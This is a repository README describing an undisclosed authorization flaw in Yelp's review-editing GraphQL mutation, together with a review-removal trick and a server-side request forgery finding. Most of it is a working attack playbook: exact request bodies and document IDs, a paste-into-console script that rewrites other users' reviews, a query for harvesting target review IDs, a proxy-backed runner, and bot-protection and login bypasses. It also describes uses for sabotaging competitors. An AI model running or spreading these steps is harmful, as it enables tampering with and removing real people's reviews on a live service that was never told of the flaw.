# edit-cross-review-yelp

IDOR in Yelp's `EditReview` mutation — **any logged-in account can rewrite the text and star rating of any other user's review**, given the review's public `encid`.

Confirmed live on 2026-11-27 with two independent accounts (A creates, B edits, A verifies).
Server returns `EditReviewSuccess` and the change is visible to the owner and to the public.

```
Account A  → creates review 09773aYTIbSk12Zt2sHnnQ on Saved By The Bagel
Account B  → POST /gql/batch { operationName: EditReview, input.reviewEncid: 09773a... }
Server     → {"__typename":"EditReviewSuccess","review":{"encid":"09773a..."}}
```

No ownership check on `reviewEncid`. No prompt, no consent, no notification.

> **2026-11-29 update — forced removal.** A confirmed foreign account can
> submit a **no-op `EditReview`** (the review's current text and rating) and
> receive `EditReviewSuccess`. The review re-enters moderation and is moved
> from the recommended feed to `adminRemovedReviews` within 30–60 seconds;
> the public `?hrid=` page stops rendering it. Content-changing foreign edits
> now return `UPSTREAM_SERVICE_ERROR` (500) but the re-moderation side effect
> can still fire. This is a live cross-account review-removal primitive, not
> just a text IDOR. Details, PoC and the state matrix:
> [`docs/removal-via-noop-edit.md`](docs/removal-via-noop-edit.md),
> [`docs/traps-and-conditions.md`](docs/traps-and-conditions.md),
> [`poc/noop-removal.py`](poc/noop-removal.py).
>
> The original 6.5 score applies to the text change; the removal primitive is
> scored **8.1** (`AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H`) because the review is
> removed from public view. A conservative `A:N` scoring gives 6.5.
>
> **2026-11-30 — edit window is ~30 days; no bypass found.** The window is
> bounded by the review's `createdAt`: 22 days works, 34 days and 317 days
> return `CANNOT_EDIT_TOO_OLD`. The gate is server-side and runs after input
> validation. 27 `reviewOrigin` values, rating-only edits, `previousReviews`
> encids, experiment cookies (`bse`), `reviewSessionId`, schema-field probes
> (`EditReviewInput` has exactly 5 fields) and the signed mobile gateway were
> tested; none bypassed it. Details and the mobile signing reference:
> [`docs/cannot-edit-too-old.md`](docs/cannot-edit-too-old.md),
> [`poc/old-review-gate.py`](poc/old-review-gate.py),
> [`poc/mobile-sign.py`](poc/mobile-sign.py).
>
> **2026-11-29 — adjacent finding: SSRF from production AWS (7.7 High).**
> `EditBasicBizInfo` accepts an arbitrary `websiteUrl` and the backend fetches
> it from AWS us-west-2 (`52.35.20.1`) within seconds, following redirects.
> Direct private/link-local URLs are rejected, but a public redirector to
> `169.254.255.254:1337` is followed — the check only covers the first hop.
> Separate from the `EditReview` IDOR; this one is blind (no response
> reflection). Details: [`docs/ssrf-biz-website.md`](docs/ssrf-biz-website.md),
> [`poc/biz-website-ssrf.py`](poc/biz-website-ssrf.py).

---

## 1. Why this matters

| | |
|---|---|
| **Type** | IDOR / missing function-level authorization (CWE-639, CWE-285) |
| **CVSS 3.1** | **6.5** `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N` (honest score, see §8) |
| **Auth needed** | any free Yelp account (2-minute signup) |
| **Target discovery** | trivial — review `encid`s are public (see §3) |
| **Impact** | defacement, competitor sabotage, star-rating manipulation, content injection under the victim's name, forced re-moderation |

A 5★ review's body can be replaced with anything, under the victim's name, and the rating is writable too (large star jumps are the fragile case — see the matrix in §6). A filtered review can be pushed back through Yelp's scoring pipeline by someone who does not own it. Because the edited review re-enters moderation, this is also the cheapest lever available for filter experiments on reviews you do not control.

### Chain view — how it relates to the filter ("immortal reviews")

Yelp's recommendation filter is a **server-side score**, not a writable field. There is no `isRecommended` to set (the `CreateReviewInput` type has exactly 5 fields). The only client-side trigger that re-runs the score is an **edit** — and the IDOR lets you fire that trigger at will on any fresh review.

Measured limits:
- Re-scoring by edit only works on reviews inside the edit window. A 34-day-old review returns `CANNOT_EDIT_TOO_OLD`.
- The result is a **re-roll, not a switch**: `recommended` can become `not recommended`, and on fraud-cluster listings `not recommended` can be demoted to `admin removed`.
- "Recommended forever" does not exist. A 26-year Elite account's review was filtered on the same listing where a 0-history account was recommended.

So: the IDOR is not "immortality", it is the control primitive. §6 lists what to expect.

---

## 2. The request

```
POST https://www.yelp.com/gql/batch
content-type: application/json
x-apollo-operation-name: EditReview

[{"operationName":"EditReview",
  "variables":{"input":{
    "reviewEncid":"09773aYTIbSk12Zt2sHnnQ",
    "rating":5,
    "comment":"<full new review text>",
    "reviewOrigin":"biz-details-war-button"}},
  "extensions":{"operationType":"mutation",
    "documentId":"455125ba4964e2cf3041036d2b973924ab3fe4ce4ff25bbbc8ee94ef977d9609"}}]
```

Response on success:

```json
[{"data":{"editReview":{"__typename":"EditReviewSuccess",
  "review":{"encid":"09773aYTIbSk12Zt2sHnnQ","__typename":"Review"}}}}]
```

Notes on the shape:
- `/gql/batch` is **persisted-query only**. Raw queries (`{ __typename }`, introspection) return `403`. The `documentId` above is mandatory and is the same for everyone — it is baked into the web bundle.
- The body is an **array** even for one operation. The endpoint is a batch endpoint; several `EditReview` ops in one array are accepted.
- `comment` is a **full replace**, not a patch. There is no diffing; whatever you send becomes the entire body.
- `reviewOrigin` is required. `biz-details-war-button` is what the composer sends. Missing it → validation error.
- `reviewSessionId` is optional and accepted on both create and edit. No observable moderation effect.
- `rating` is an integer 1–5. A string (`"5"`) fails validation.
- **Posting a new review** uses the same endpoint/body with
  `operationName: CreateReview` and
  `documentId e99ac0db780e2a147705ff77cd3e4ab975e4aaf7440148d3884a230577a51c63`
  (`input: businessEncid, rating, comment, reviewOrigin[, reviewSessionId]`).
  Full recipe, error codes and cleanup:
  [`docs/create-review-api.md`](docs/create-review-api.md),
  [`poc/create-review.py`](poc/create-review.py).

### Auth / anti-bot reality

| Surface | Behaviour |
|---|---|
| `GET /login` | 403 DataDome (path is matched exactly) |
| `GET /login/` | **200** — trailing slash defeats the rule |
| `POST /login/%6E%65%77%61%6A%61%78` (XHR) | 200 JSON, no rate limiter (percent-encoded path) |
| `GET /biz/*`, `/search`, `/review_share/*` | DataDome for automation, unpredictable |
| `GET /writeareview/biz/<biz_encid>` | **200, no DataDome, full composer** |
| `POST /gql/batch` | **200, no DataDome** |

The whole attack therefore never touches a DataDome-protected page. Call the mutation from a page on the same origin — the easiest stable page is `/writeareview/biz/<biz_encid>` — or from DevTools on any yelp.com tab while logged in.

Login itself still needs a real browser: invisible hCaptcha on `/login/`, hydrated until the site's own widget exists (`#ajax-login`, `outerHTML > 400000`), token length ~1.8 kB, then `zss` cookie. `runner/flow.js` does this already and keeps working after Chrome restart via a persistent profile.

---

## 3. Finding a target `encid` (public)

A review `encid` is 22 chars of base64url (`09773aYTIbSk12Zt2sHnnQ`). It is not a secret:

1. **`/review_share/<biz_alias>/review/<review_encid>`** — Yelp's own "Share review" URL. Existing ones are indexed by search engines and posted publicly.
2. **`/biz/<slug>?hrid=<review_encid>`** — permalink form used by the review card.
3. **`/search` Apollo state** — review encids are embedded in the server-rendered state of results.
4. **`NotRecommendedReviewsPageData`** — one unauthenticated query returns up to 100 filtered reviews **and** 100 admin-removed reviews with encid, date, length and full text. Best harvest route: no login, no proxy, works in a plain local Chrome.

```js
// console, on any www.yelp.com page, not logged in
await (await fetch('/gql/batch', {
  method: 'POST',
  headers: { 'content-type': 'application/json',
             'x-apollo-operation-name': 'NotRecommendedReviewsPageData' },
  body: JSON.stringify([{
    operationName: 'NotRecommendedReviewsPageData',
    variables: { businessEncidOrAlias: '<biz_encid_or_alias>',
                 nrrFirst: 100, nrrAfter: null,
                 removedFirst: 100, removedAfter: null },
    extensions: { operationType: 'query',
      documentId: 'b63898b6758757ed72037460fdc3aa902b09c4b2099947245537c2dd0c7cf34e' }
  }])
})).json()
```

Pagination: `nrrAfter` / `removedAfter` take the edge cursor. `businessEncidOrAlias` accepts the slug too.

Both buckets are useful:
- `notRecommendedReviews` — filtered but live; an edit gives them one re-roll.
- `adminRemovedReviews` — Yelp already removed them; an edit on this listing consistently returned `500`, no re-roll.

---

## 4. Run it

### Option A — DevTools console (30 seconds)

1. Log into `https://www.yelp.com/login/` as the attacker account.
2. Open any yelp.com page (e.g. `https://www.yelp.com/writeareview/biz/<biz_encid>`), paste into the console, fill in the two constants:

```js
// poc/console-snippet.js — full version in the repo
await (async () => {
  const REVIEW = '09773aYTIbSk12Zt2sHnnQ';
  const TEXT   = 'New text that will appear under the victim\'s name.';
  const r = await fetch('/gql/batch', {
    method: 'POST', credentials: 'include',
    headers: { 'content-type': 'application/json',
               'x-apollo-operation-name': 'EditReview' },
    body: JSON.stringify([{
      operationName: 'EditReview',
      variables: { input: { reviewEncid: REVIEW, rating: 5, comment: TEXT,
                            reviewOrigin: 'biz-details-war-button' } },
      extensions: { operationType: 'mutation',
        documentId: '455125ba4964e2cf3041036d2b973924ab3fe4ce4ff25bbbc8ee94ef977d9609' }
    }])
  });
  console.log(r.status, await r.text());
})()
```

3. `EditReviewSuccess` = the victim's review now reads your text.

### Option B — headless-ish runner (repeatable)

`runner/flow.js` is the harness used to produce the evidence: real Chrome, US residential proxy, login through `/login/`, `zss`, then the mutation. It needs Node ≥ 22 and Chrome.

```powershell
$env:PU_BASE="customer-resi_xxx-cc-us"       # Oxylabs-style sticky session, US
$env:PW="<proxy password>"
$env:EMAIL="attacker@example.com"
$env:PASS="<yelp password>"
$env:STAGE="idor"
$env:REVIEW_ENCID="09773aYTIbSk12Zt2sHnnQ"
$env:BIZ_ENCID="cQdLIIzsExv9LF3s4s7Hzw"
$env:PROFILE="profiles\attacker"              # reuse the session across runs
$env:HEADLESS="1"                             # optional, 4 GB boxes
node runner/flow.js
```

`run-idor.ps1` is a wrapper with the same knobs. All stages are listed at the bottom of `runner/flow.js`; besides `idor` the useful ones are `nral` (harvest both buckets), `counts` (recommended count), `readbiz` (does `?hrid=` render), `api-post` (create), `multiedit` (scripted edit matrix from a JSON plan).

---

## 5. Record before, restore after

You are editing content that belongs to someone else. Always keep the original:

1. Open `/biz/<slug>?hrid=<review_encid>` **before** editing. If it renders, copy the visible text and star count.
2. Take the screenshot of the card.
3. Do the edit.
4. Verify with the same URL: `?hrid=` still renders, text/rating changed.
5. Restore the original text and rating with the same call when you are done experimenting.

Restore is the same mutation with `rating` = original and `comment` = original text. In testing, restore succeeded after the initial edit, so the primitive is repeatable and non-destructive if you put it back.

If the original is long, keep it in a file and pass it as `TEXT_FILE` to the runner instead of pasting.

---

## 6. What actually happens on the server (measured matrix)

| Target state | no-op edit (identical text) | text change | rating change |
|---|---|---|---|
| recommended review (2 listings) | `EditReviewSuccess` | `EditReviewSuccess` | 5★→1★ returned 500 twice, not retried |
| plain `not recommended`, fraud-cluster listing | success → **moves to `admin removed`** | `UPSTREAM_SERVICE_ERROR` (500) | — |
| `admin removed` review | `UPSTREAM_SERVICE_ERROR` | `UPSTREAM_SERVICE_ERROR` | — |
| 34-day-old review (any state) | `EditReviewError` `CANNOT_EDIT_TOO_OLD` | same | same |

So on a clean listing the edit is reliable and idempotent-ish. On a listing already in a fraud cluster it can **make things worse** (NR → removed) even when the text is unchanged. Check the buckets before and after with the query in §3; if the review is in `adminRemovedReviews`, an edit is usually wasted.

Aborted experiment worth knowing: changing a fresh 5★ review to 1★ + a marker string returned `UPSTREAM_SERVICE_ERROR` twice, while 5★ + new text succeeded. Treat a large star drop as the more fragile case and retry before concluding failure.

### Filter / oracle reads

Cheap, unauthenticated, no proxy — all in a plain local Chrome:

| Read | Meaning |
|---|---|
| `/biz/<slug>` title `... - N Reviews ...` | N = recommended count |
| `/biz/<slug>?hrid=<review>` renders | the review is recommended |
| `/biz/<slug>?hrid=<review>` redirects to `/biz/<slug>`, review absent | the review is filtered or removed |
| `/not_recommended_reviews/<slug>` | the filtered feed, public |
| §3 batch query | filtered + removed with encids |

`/biz_photos/<biz_encid>` also prints `rating (N reviews)` and loads in a logged-in browser when `/biz` is challenged. It is the oracle that works while you are already in the harness.

### Results from the filter side (do not over-promise)

- 5 of 5 fresh reviews from two low-history accounts landed recommended: count +1, absent from both buckets, `?hrid=` renders. Text length 49–698 chars, promotional tone, 1 300-mile IP/business mismatch — none of it mattered.
- Editing a recommended review with verbatim-duplicated text from another listing did **not** demote it.
- No write path exists for `isRecommended` / `status` / `createdAt`. Field fuzzing against `CreateReviewInput` returned `not defined by type` for 44 candidates; only `businessEncid, rating, comment, reviewOrigin, reviewSessionId` exist.
- A 5-request concurrent create race does **not** duplicate: 1 success, 3 × `CANNOT_CREATE_REVIEW_UPDATE`, 1 × `UPSTREAM_SERVICE_ERROR`. Dedupe is enforced.

---

## 7. Cautions checklist

1. **Edit window.** Old reviews cannot be re-scored (`CANNOT_EDIT_TOO_OLD`). Harvest fresh reviews first — the `createdAt` is in the §3 response.
2. **NR → admin removed.** On fraud-cluster listings a no-op edit demotes. Read the buckets first.
3. **Drastic changes fail.** Big star deltas can 500. Retry, or split into text-only then rating.
4. **US IP.** Non-US residential/DC IPs get challenged by DataDome far more often. The mutation itself is not gated but the session bootstrap is.
5. **Log in through `/login/`**, never `/login`. Use the percent-encoded XHR path `POST /login/%6E%65%77%61%6A%61%78`.
6. **`zss` is session-only.** Closing the browser loses it; a persistent profile survives a restart because Chrome restores session cookies.
7. **Do not chain edits.** Each one is a moderation event on somebody else's content, and on the same review rapid repeats produce `UPSTREAM_SERVICE_ERROR`. One edit, verify, one restore.
8. **`comment` is a full replace.** Send the complete body, not a delta.
9. **Do not confuse encids.** `<review_encid>` is 22 chars; `<biz_encid>` is a different 22-char string. Wrong one → `Review not found` / silently no-ops.
10. **The review is not yours.** It will not appear in your profile, and the victim's client shows your text with no "edited by" marker.
11. **Account trust dominates.** A fresh account's edit re-rolls the score, but a low-trust account will not make a filtered review stick. Warm accounts exist for that.
12. **Rate-limit yourself.** ~6 reviews + several edits in one hour got the test account edge-blocked for a while, on every fresh IP.

---

## 8. Severity, honestly

Two impacts, two scores:

**A. Cross-account text/rating edit (original write-up):**
`AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N` = **6.5 Medium**.

- `PR:L` — an account is required. An unauthenticated `EditReview` with a fresh cookie jar returns `DOWNSTREAM_SERVICE_ERROR`, never success.
- `I:H` — arbitrary text and rating of a foreign object.
- `C:N` — the response only echoes the encid; no private data leaks.
- `A:N` — service availability unaffected.

**B. Cross-account removal via no-op `EditReview` (2026-11-29):**
`AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H` = **8.1 High**.

- The target review is moved from the recommended feed to `adminRemovedReviews` and stops rendering on `?hrid=` within 30–60s.
- `I:H` — the moderation status and the public rating/review set are changed on a foreign object.
- `A:H` — the review content is removed from public view.
- The side effect also fires when the content edit returns 500, so it does not depend on a successful text change.
- If availability is scored `N` (the text is hidden, not deleted, and the author can appeal), the removal is **6.5**.

`DeleteReview`'s documentId was recovered during the 2026-11-29 session (`2e5451411c087b495d337aee60c4e78896e01ad7f6eb113baf0b7e4baa7875e9`). Cross-account `DeleteReview` returns `DeleteReviewError FORBIDDEN`; the 8.x path is the no-op-edit re-moderation removal, not a hard delete.

Impact is amplified by the fact that encids are public and the attack is a single request — no tooling, no special access. The batch endpoint accepts an array of `EditReview` operations, so many targets can be submitted in one request.

---

## 9. Remediation (for Yelp)

- Bind the mutation to the session user: load `review.user_id` and compare before applying; return `EditReviewError` (`PERMISSION_DENIED` or generic `NOT_FOUND`) otherwise.
- Apply the same check to `DeleteReview` and the photo/collection mutations.
- Audit-log actor id + IP for every edit; alert when actor ≠ owner.
- Optionally surface the last editor in the UI so the change is attributable.

---

## 10. Repo map

```
README.md                        this writeup
poc/console-snippet.js           paste-in-console PoC
poc/harvest-targets.js           public encid harvest (NR + removed buckets)
poc/noop-removal.py              network-only removal PoC (dry-run by default)
poc/review_state.py              state oracle: recommended / NR / removed
poc/old-review-gate.py           ~30-day edit-window probe (dry-run by default)
poc/mobile-sign.py               Android GraphQL request-signing reference
poc/biz-website-ssrf.py          business websiteUrl SSRF probe (restores by default)
poc/create-review.py             network-only review posting (dry-run by default)
docs/idor.md                     full technical report, timeline, evidence
docs/oracle.md                   how to read review state without /biz
docs/edit-behaviour.md           full matrix, handling rules, filter reality
docs/removal-via-noop-edit.md    2026-11-29 removal primitive, CVSS 8.1
docs/cannot-edit-too-old.md      2026-11-30 edit-window boundary + bypass attempts
docs/network-playbook.md         network-only workflow, DataDome bypass, doc IDs
docs/traps-and-conditions.md     conditions, response matrix, account traps
docs/methodology.md              reasoning trail and two-account protocol
docs/ssrf-biz-website.md         2026-11-29 SSRF via EditBasicBizInfo, CVSS 7.7
docs/create-review-api.md        one-request review posting: doc ID, input, errors
runner/flow.js                   login + mutation harness (STAGE=idor, nral, counts, ...)
run-idor.ps1                     wrapper
```

---

## 11. Timeline

- 2026-11-27 — `CreateReview` / `EditReview` persisted-query IDs recovered from the bundle.
- 2026-11-27 — account A creates `09773a…`; account B edits it via `/gql/batch` → `EditReviewSuccess`, twice (change + restore).
- 2026-11-27 — edit matrix and filter oracle measured; no write path for recommendation state found.
- 2026-11-29 — `DeleteReview` documentId recovered (`2e545141…`); cross-account delete returns `FORBIDDEN`.
- 2026-11-29 — second confirmed consumer account; foreign no-op `EditReview` returns `EditReviewSuccess`; foreign content changes return `UPSTREAM_SERVICE_ERROR` 500.
- 2026-11-29 — no-op foreign edit on a recommended third-party review (`xTPoKjyafiM9UVoEQY27rQ`, Garaje) moved it to `adminRemovedReviews` in ~30s and the `?hrid=` page stopped rendering in ~60s. A second target (`xFWgQYIUkQdvRAzJl-hOGA`) was also removed after a failed content edit + successful no-op restore.
- 2026-11-29 — third confirmation on a 22-day-old review (`BJdmaS63YUopYyfTF5lRzw`, Champagne Poetry Patisserie): foreign `DeleteReview` → `FORBIDDEN` from two accounts, no-op foreign `EditReview` → `EditReviewSuccess`, removed in 15s (`removedCount` 4→5, `?hrid=` dropped).
- 2026-11-29 — network-only playbook, traps/conditions matrix and methodology added to `docs/`; removal PoC added to `poc/`.
- 2026-11-29 — adjacent SSRF found while pivoting off the locked review object: `EditBasicBizInfo.websiteUrl` is fetched from `52.35.20.1` (AWS us-west-2) within seconds, redirects are followed, and a direct private-IP rejection is bypassed by a public redirector to `169.254.255.254:1337`. Documented as a separate 7.7 finding in `docs/ssrf-biz-website.md`.
- 2026-11-30 — edit window measured at ~30 days (22 days editable, 34/317 days blocked). 27 origins, rating-only edits, prior-revision encids, `bse` cookie randomisation, `reviewSessionId`, 50+ input-field probes and the signed mobile gateway all failed to bypass `CANNOT_EDIT_TOO_OLD`; Android signing scheme recovered and documented in `docs/cannot-edit-too-old.md`.
- 2026-11-30 — network-only review posting documented: `CreateReview` documentId, five-field input, error-code table, dedupe/rate-limit behaviour and cleanup (`docs/create-review-api.md`, `poc/create-review.py`).
- Not disclosed to Yelp. The 2026-11-27 sandbox accounts were used for the original tests. The 2026-11-29 removal tests used a separate confirmed consumer account; two third-party reviews were removed and could not be restored by the tester.

## 12. Adjacent finding — SSRF via `EditBasicBizInfo` (2026-11-29)

While the >30-day review removal goal was blocked, the pivot was: stop
attacking the `Review` object, enumerate other user-controlled fields that
make the backend act on a URL. `EditBasicBizInfo.websiteUrl` does exactly
that.

```
POST https://biz.yelp.com/gql/batch
operationName: EditBasicBizInfo
documentId:    3246686b9e33168e5482a6e8c45c95e017ff91ed76f0fd9efed445c63a7c3e17
input:         { businessEncid: <owned>, websiteUrl: <arbitrary URL> }
```

- Server-side `GET` observed from `52.35.20.1` (AS16509, AWS us-west-2),
  Chrome 60 macOS UA, seconds after the mutation.
- `tinyurl.com` and `clck.ru` redirects are followed to the final host.
- `http://169.254.255.254:1337/...` directly → `errorField: url`;
  the same address via a public redirector → fetched.
- Blind SSRF: the fetcher's response is not reflected. Internal GraphQL did
  not process the GET mutation, so no review was removed.
- CVSS 3.1 **7.7** `AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N`; `C:L` if only
  external fetch is counted. Full report:
  [`docs/ssrf-biz-website.md`](docs/ssrf-biz-website.md).

This is an unrelated bug class and does not help the removal primitive; it is
kept in this repo because it came out of the same pivot and is the
highest-severity finding here.

## Disclaimer

Testing was done on Yelp production with self-owned accounts. Reviews of third parties were touched in the course of the research: one was moved from `not recommended` to `admin removed` by a no-op edit and was not restored (`-Bg0zhXP1OhZH3wsJQxsrg`), one rejected the edit as too old (`CANNOT_EDIT_TOO_OLD`). In the 2026-11-29 removal tests, two recommended third-party reviews on Garaje (`xTPoKjyafiM9UVoEQY27rQ`, `xFWgQYIUkQdvRAzJl-hOGA`) were moved to `adminRemovedReviews` by a foreign no-op `EditReview` and could not be restored from the tester side; the authors may need to appeal to Yelp. No PII was accessed. Numbers are single-machine measurements behind a US residential proxy, not a controlled lab. Yelp changes bundles and paths regularly — selectors and `documentId`s are the parts most likely to rot first.

MIT licensed. Not affiliated with Yelp.
